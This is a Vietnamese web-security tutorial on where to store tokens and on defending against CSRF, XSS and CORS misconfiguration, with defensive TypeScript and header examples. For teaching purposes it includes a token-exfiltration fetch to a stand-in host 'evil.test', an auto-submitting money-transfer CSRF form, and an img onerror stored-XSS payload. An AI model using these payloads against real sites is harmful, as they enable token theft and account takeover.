---
title: "Lưu token ở đâu, CSRF, XSS và CORS"
status: done
---

# Lưu token ở đâu, CSRF, XSS và CORS

> [!summary] Tóm tắt
> - Trình duyệt không có chỗ lưu token nào an toàn trước **XSS**. Cái khác nhau là kẻ tấn công **mang token đi** được hay không.
> - Tốt nhất cho web: **BFF**, token nằm ở server, trình duyệt chỉ có cookie `HttpOnly`.
> - Dùng cookie thì phải chống **CSRF**: kiểm `Sec-Fetch-Site`/`Origin`, hoặc CSRF token, cộng `SameSite`.
> - Chống XSS bằng escape đúng ngữ cảnh, sanitize HTML, rồi thêm CSP làm lớp cuối.
> - **CORS không phải** cơ chế chống CSRF hay xác thực.

## Mục lục

- [1. Các chỗ lưu trong trình duyệt](#1-các-chỗ-lưu-trong-trình-duyệt)
- [2. Client không phải trình duyệt](#2-client-không-phải-trình-duyệt)
- [3. BFF (Backend for Frontend)](#3-bff-backend-for-frontend)
- [4. CSRF](#4-csrf)
- [5. XSS](#5-xss)
- [6. CORS](#6-cors)
- [7. Lỗi thường gặp](#7-lỗi-thường-gặp)
- [8. Câu hỏi phỏng vấn](#8-câu-hỏi-phỏng-vấn)

## 1. Các chỗ lưu trong trình duyệt

| Chỗ lưu | XSS đọc được token | Tự gửi (nguy cơ CSRF) | Còn sau reload | Nhận xét |
|---|---|---|---|---|
| `localStorage` | Có | Không | Có | Tiện nhưng lộ lâu dài |
| `sessionStorage` | Có | Không | Trong tab | Không khá hơn về XSS |
| `IndexedDB` | Có (khoá `CryptoKey` non-extractable thì không xuất được) | Không | Có | Dùng cho khoá DPoP |
| Biến trong bộ nhớ | Khó hơn | Không | Không | Cần refresh qua cookie khi reload |
| Cookie `HttpOnly` | **Không** | **Có** | Có | Cần chống CSRF |

Hai cột giữa là hai loại tấn công kéo ngược nhau. Nếu JavaScript tự gắn token thì JavaScript (kể cả của kẻ tấn công) phải đọc được nó. Nếu browser tự gắn thì script không cần đọc, nhưng request do trang khác khởi tạo cũng có thể được gắn.

Hậu quả của cùng một lỗ XSS:

- Token trong `localStorage`: một dòng `fetch('https://evil.test/?t=' + localStorage.token)` là token nằm trên máy kẻ tấn công, dùng được cả khi user đã đóng tab.
- Cookie `HttpOnly`: script chỉ gọi được API **trong lúc trang đang mở**, từ browser nạn nhân.

Biến trong bộ nhớ không phải lá chắn: script độc có thể bọc `window.fetch` để đọc header `Authorization` của request kế tiếp.

> [!warning]
> "`HttpOnly` an toàn" chỉ đúng với việc **đọc trộm**. Script độc chạy trên trang của bạn vẫn gọi API thay user. XSS phải được chặn từ gốc.

## 2. Client không phải trình duyệt

| Client | Nơi lưu |
|---|---|
| iOS | Keychain |
| Android | Dữ liệu mã hoá bằng khoá trong Android Keystore |
| Desktop, CLI | Credential store của hệ điều hành |
| Server | Secret manager, không nằm trong code |

Ở đây không có cookie tự đính kèm theo kiểu trình duyệt, nên không có CSRF; rủi ro là máy bị chiếm, backup, hoặc token bị ghi vào log và file cấu hình.

## 3. BFF (Backend for Frontend)

[RFC 10017, OAuth 2.0 for Browser-Based Applications](https://www.rfc-editor.org/rfc/rfc10017) (BCP, tháng 8/2026) xếp ba kiến trúc theo độ an toàn giảm dần:

| Kiến trúc | Token ở đâu | Ghi chú |
|---|---|---|
| **BFF** | Chỉ ở server | Khuyến nghị mạnh cho ứng dụng doanh nghiệp và dữ liệu nhạy cảm |
| Token-mediating backend | Server lấy token, browser nhận access token | Khi không proxy được mọi API |
| Browser là OAuth client | Toàn bộ ở browser | Phơi nhiễm nhất, bắt buộc PKCE |

```mermaid
sequenceDiagram
    participant B as Browser
    participant F as BFF
    participant A as Authorization server
    participant API as API
    B->>F: GET /login
    F->>A: authorization code + PKCE (confidential client)
    A-->>F: access token, refresh token
    F-->>B: Set-Cookie session HttpOnly
    B->>F: GET /api/orders (cookie)
    F->>API: gắn Authorization Bearer
    API-->>F: dữ liệu
    F-->>B: dữ liệu
```

Mỗi request, BFF tra [session](03-sessions-and-cookies.md) theo cookie, lấy access token (refresh nếu hết hạn), gắn vào request tới API. Cái giá: mọi traffic API đi qua BFF (thêm một hop, thêm thứ phải scale), BFF có trạng thái, và vì dùng cookie nên phải chống CSRF.

## 4. CSRF

**Cross-Site Request Forgery**: trang độc khiến trình duyệt của nạn nhân gửi request tới site của bạn, cookie tự đính kèm. Kẻ tấn công không cần đọc response, chỉ cần hành động được thực hiện. Token trong header `Authorization` do JavaScript tự gắn thì không bị CSRF.

Tấn công từng bước, giả sử `bank.example` dùng cookie `SameSite=None` và không có phòng thủ nào:

1. An đăng nhập `bank.example`, browser giữ cookie `sid`.
2. An mở một trang trên `evil.test`. Trang chứa:

```html
<form action="https://bank.example/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="5000000">
</form>
<script>document.forms[0].submit()</script>
```

3. Browser gửi, tự đính cookie:

```http
POST /transfer HTTP/1.1
Host: bank.example
Cookie: sid=Qm9x…
Origin: https://evil.test
Sec-Fetch-Site: cross-site
Content-Type: application/x-www-form-urlencoded

to=attacker&amount=5000000
```

4. Server chỉ kiểm `sid`, thấy hợp lệ, chuyển tiền. Same-origin policy không giúp: nó chặn `evil.test` **đọc** response, không chặn việc **gửi**.

Request giả khác request thật đúng ở những gì server có thể kiểm: `Origin`, `Sec-Fetch-Site`, và việc nó không chứa bí mật mà chỉ trang thật đọc được.

### 4.1. Các lớp phòng thủ

| Cách | Cơ chế | Cần state |
|---|---|---|
| **Fetch Metadata** | Trình duyệt gửi `Sec-Fetch-Site`, script trang web không đặt được | Không |
| Kiểm `Origin` | So với origin cho phép, dùng làm fallback | Không |
| Synchronizer token | Token lưu trong session, client gửi lại | Có |
| Signed double-submit cookie | HMAC gắn với session ID, gửi cả cookie và header | Không |
| `SameSite=Lax/Strict` | Trình duyệt không gửi cookie cross-site | Chỉ là **lớp bổ sung** |
| Xác thực lại | Cho thao tác rất nhạy cảm | |

`SameSite=Lax` chặn được form ở trên (POST cross-site không mang cookie), nhưng còn các khe: subdomain bị chiếm vẫn là **same-site**; endpoint `GET` có tác dụng phụ vẫn nhận cookie khi điều hướng top-level; hành vi mặc định khác nhau giữa các browser.

**Synchronizer token**: server sinh giá trị ngẫu nhiên lưu trong session, đưa cho trang của mình; request đổi dữ liệu phải gửi lại nó trong header hoặc field ẩn. `evil.test` không đọc được trang của bạn nên không biết giá trị.

**Signed double-submit cookie**: không lưu gì ở server. Token là `random.HMAC(key, sessionId, random)`, đặt trong một cookie **không** `HttpOnly`; JavaScript của trang đọc rồi chép vào header. Trang khác khiến browser gửi được cookie nhưng không đọc được để chép vào header. Gắn HMAC với session ID để kẻ tấn công ghi được cookie (qua subdomain) cũng không nhét token của chính họ vào phiên nạn nhân:

```ts
// chạy: node csrf-token.ts
import { createHmac, randomBytes, timingSafeEqual } from 'node:crypto';

const key = randomBytes(32);
// mã hoá kèm độ dài để hai cặp (sessionId, nonce) khác nhau không ghép ra cùng chuỗi
const mac = (sessionId: string, nonce: string) =>
  createHmac('sha256', key).update(`${sessionId.length}!${sessionId}!${nonce.length}!${nonce}`).digest();

function issue(sessionId: string): string {
  const nonce = randomBytes(16).toString('base64url');
  return `${nonce}.${mac(sessionId, nonce).toString('base64url')}`;
}

function check(sessionId: string, cookie = '', header = ''): boolean {
  if (cookie !== header) return false;
  const [nonce, sig = ''] = header.split('.');
  const given = Buffer.from(sig, 'base64url');
  const wanted = mac(sessionId, nonce);
  return given.length === wanted.length && timingSafeEqual(given, wanted);
}

const victim = issue('sess-victim');
console.log(check('sess-victim', victim, victim)); // true
console.log(check('sess-victim', victim, '')); // false: trang khác không chép được vào header
const planted = issue('sess-attacker');
console.log(check('sess-victim', planted, planted)); // false: token của phiên khác
```

Quy tắc kèm theo: **không** đổi dữ liệu bằng `GET`; API JSON nên từ chối `Content-Type` dạng form hoặc `text/plain` (form HTML gửi được body trông như JSON với `text/plain` mà không cần preflight); form đăng nhập cũng cần bảo vệ. **Login CSRF** là khi kẻ tấn công khiến nạn nhân đăng nhập vào tài khoản **của kẻ tấn công**, rồi nạn nhân nhập thẻ hay dữ liệu vào đó.

### 4.2. Middleware Fetch Metadata

```ts
// chạy: node csrf.ts
import { createServer, type IncomingMessage } from 'node:http';
import type { AddressInfo } from 'node:net';

const TRUSTED = new Set(['https://admin.example.com']);
const SAFE = new Set(['GET', 'HEAD', 'OPTIONS']);

function allowed(req: IncomingMessage): boolean {
  if (SAFE.has(req.method!)) return true;
  const origin = req.headers.origin;
  if (origin && TRUSTED.has(origin)) return true;

  const site = req.headers['sec-fetch-site'];
  if (site) return site === 'same-origin' || site === 'none';
  if (!origin) return true; // không phải trình duyệt (curl, server): không có cookie để lợi dụng
  return URL.canParse(origin) && new URL(origin).host === req.headers.host;
}

const server = createServer((req, res) => {
  res.writeHead(allowed(req) ? 200 : 403).end();
});

server.listen(0, async () => {
  const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}/transfer`;
  const post = async (headers: Record<string, string>) =>
    (await fetch(url, { method: 'POST', headers })).status;

  // fetch của Node cho đặt các header này, trình duyệt thì không cho script đặt
  console.log(await post({ 'sec-fetch-site': 'same-origin' })); // 200
  console.log(await post({ 'sec-fetch-site': 'cross-site' })); // 403
  console.log(await post({ 'sec-fetch-site': 'same-site' })); // 403
  console.log(await post({ 'sec-fetch-site': 'cross-site', origin: 'https://admin.example.com' })); // 200
  console.log(await post({ origin: 'https://evil.example' })); // 403
  console.log(await post({ origin: 'null' })); // 403
  server.close();
});
```

`none` là request do chính user khởi tạo (gõ URL, bookmark). Fallback theo `Origin` cần cho browser cũ và cho trang không chạy trên HTTPS (browser chỉ gửi `Sec-Fetch-Site` tới origin an toàn). Fallback này so với `Host`, nên reverse proxy viết lại `Host` sẽ gây `403` oan; khai báo origin công khai trong `TRUSTED`.

NestJS 12.1+ có sẵn đúng logic này (mặc định từ chối cả `same-site`):

```ts
app.enableCsrfProtection({
  trustedOrigins: ['https://admin.example.com'],
  exclude: [{ path: 'webhooks/stripe', method: RequestMethod.POST }], // webhook xác thực bằng chữ ký
});
```

Gọi ngay sau `NestFactory.create()`. Origin được CORS cho phép **không** tự động được tin. WebSocket upgrade không được kiểm tra, phải tự kiểm `Origin`.

## 5. XSS

**Cross-Site Scripting**: dữ liệu không tin cậy được trình duyệt chạy như code. Ba dạng: stored (lưu trong DB), reflected (phản chiếu từ request), DOM-based (JavaScript phía client tự chèn).

Một vụ stored XSS từng bước:

1. Kẻ tấn công gửi bình luận: `<img src=x onerror="fetch('/api/me/email',{method:'PUT',body:'a@evil.test'})">`.
2. Server lưu nguyên chuỗi vào database. Bản thân việc lưu chưa gây hại.
3. Trang hiển thị ghép chuỗi: `el.innerHTML = comment.text`.
4. Browser của mỗi người xem parse ra thẻ `img`, tải `x` thất bại, chạy `onerror`. (Thẻ `<script>` chèn bằng `innerHTML` không chạy, nhưng event handler thì có.)
5. Request đi từ **đúng origin**: cookie `HttpOnly` được gửi, `Sec-Fetch-Site: same-origin`, script đọc được cả CSRF token. Mọi phòng thủ CSRF đều qua.

Gốc của lỗi là trộn dữ liệu vào ngữ cảnh code. Phòng ở **lúc xuất ra**, theo ngữ cảnh:

```ts
// chạy: node escape.ts
const escapeHtml = (s: string) =>
  s.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]!);

const safeUrl = (s: string) => (URL.canParse(s) && ['http:', 'https:'].includes(new URL(s).protocol) ? s : '#');

console.log(escapeHtml('<img src=x onerror=alert(1)>')); // &lt;img src=x onerror=alert(1)&gt;
console.log(safeUrl('JavaScript:alert(1)')); // #
console.log(safeUrl('https://example.com/a')); // https://example.com/a
```

Sau khi escape, browser hiển thị ký tự `<` thay vì mở một thẻ. Hàm này chỉ đúng cho **nội dung text và attribute có đặt trong dấu nháy**; ngữ cảnh JavaScript, CSS, URL cần quy tắc khác, nên hãy để template engine hoặc framework làm. Escape HTML cũng không chặn `javascript:` trong `href`, đó là việc của `safeUrl`. Với DOM-based XSS, nguồn là `location.hash` hay `postMessage` chảy vào `innerHTML`, `eval`; server không nhìn thấy gì, thay bằng `textContent`.

| Nguồn gốc | Phòng |
|---|---|
| Ghép chuỗi HTML | Template tự escape (React, Angular), không `innerHTML` |
| `dangerouslySetInnerHTML`, `bypassSecurityTrust*` | Sanitize bằng thư viện (DOMPurify) |
| `href` do user nhập (`javascript:`) | Chỉ cho `http:`/`https:` |
| Script bên thứ ba | Giảm số lượng, Subresource Integrity |
| Lớp phòng thủ cuối | **Content-Security-Policy** dùng nonce, Trusted Types |

```http
Content-Security-Policy: default-src 'self'; script-src 'nonce-R4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

Với policy này, browser chỉ chạy `<script nonce="R4nd0m">` (và script do nó nạp, nhờ `'strict-dynamic'`); `onerror="..."` inline ở ví dụ trên bị chặn vì không có nonce. Nonce phải ngẫu nhiên **cho mỗi response**, nếu cố định thì kẻ tấn công chép được. CSP không sửa lỗ hổng (HTML chèn vào vẫn được render), nó chỉ hạn chế thứ chạy được. Triển khai bằng `Content-Security-Policy-Report-Only` trước để thu báo cáo vi phạm. API Nest gắn security header bằng `helmet` (9.0.0): `app.use(helmet())`; CSP của trang HTML phải đặt ở nơi phục vụ HTML.

## 6. CORS

**Same-origin policy** chặn JavaScript của origin A đọc response từ origin B. **CORS** là cách B **nới lỏng** quy tắc đó. Với request `PUT` JSON từ `app.example.com` tới `api.example.com`, browser hỏi trước:

```http
OPTIONS /orders/1
Origin: https://app.example.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type

204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: PUT
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Credentials: true
```

Preflight đạt thì `PUT` thật mới được gửi, và response của nó cũng phải có `Access-Control-Allow-Origin`.

```ts
app.enableCors({
  origin: ['https://app.example.com'], // allowlist, không phản chiếu Origin tuỳ ý
  credentials: true, // khi cần cookie; không dùng được cùng '*'
});
```

- CORS do **trình duyệt** thực thi. curl hay server khác không bị ảnh hưởng, nên nó không bảo vệ API.
- "Simple request" (form POST) vẫn được gửi đi dù CORS không cho đọc response. Đó là lý do CORS không chống được CSRF.
- Request có header tự đặt (như `Authorization`), `Content-Type: application/json`, hoặc method như `PUT`/`DELETE` sẽ có **preflight** `OPTIONS`.
- Guard xác thực không được chặn `OPTIONS`: preflight không mang cookie hay `Authorization`, trả `401` thì browser báo lỗi CORS.
- Server phản chiếu mọi `Origin` kèm `credentials: true` cho phép **bất kỳ** trang nào đọc dữ liệu của user đang đăng nhập (khi cookie được gửi).

## 7. Lỗi thường gặp

| ❌ Sai | ✅ Đúng |
|---|---|
| Lưu refresh token trong `localStorage` | Cookie `HttpOnly` hoặc BFF |
| `origin: true` cùng `credentials: true` | Allowlist |
| Nghĩ `SameSite=Lax` là đủ | Thêm Fetch Metadata hoặc token |
| `GET /delete-account` | `POST`/`DELETE` |
| Double-submit cookie không ký | Ký HMAC gắn với session |
| Truyền token qua query khi redirect | Authorization code hoặc cookie |

## 8. Câu hỏi phỏng vấn

> [!question]- Nên lưu token ở localStorage hay cookie?
> Với web của chính bạn: cookie `HttpOnly; Secure; SameSite` cộng chống CSRF, tốt nhất theo mô hình BFF. `localStorage` cho XSS lấy token đem đi dùng nơi khác.

> [!question]- XSS và CSRF khác nhau ra sao?
> XSS chạy code của kẻ tấn công **trong** origin của bạn, đọc và làm được mọi thứ user làm được. CSRF chỉ **gửi** request từ ngoài vào, lợi dụng cookie tự đính kèm, không đọc được response. XSS vô hiệu hoá mọi cách chống CSRF.

## Tham khảo

- [OWASP CSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [NestJS: CSRF protection](https://docs.nestjs.com/security/csrf)
- [MDN: CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)

---

← [Access token và refresh token: rotation, reuse detection, tự động làm mới](05-access-and-refresh-tokens.md) · [OAuth 2.x và OpenID Connect](07-oauth2-and-openid-connect.md) →
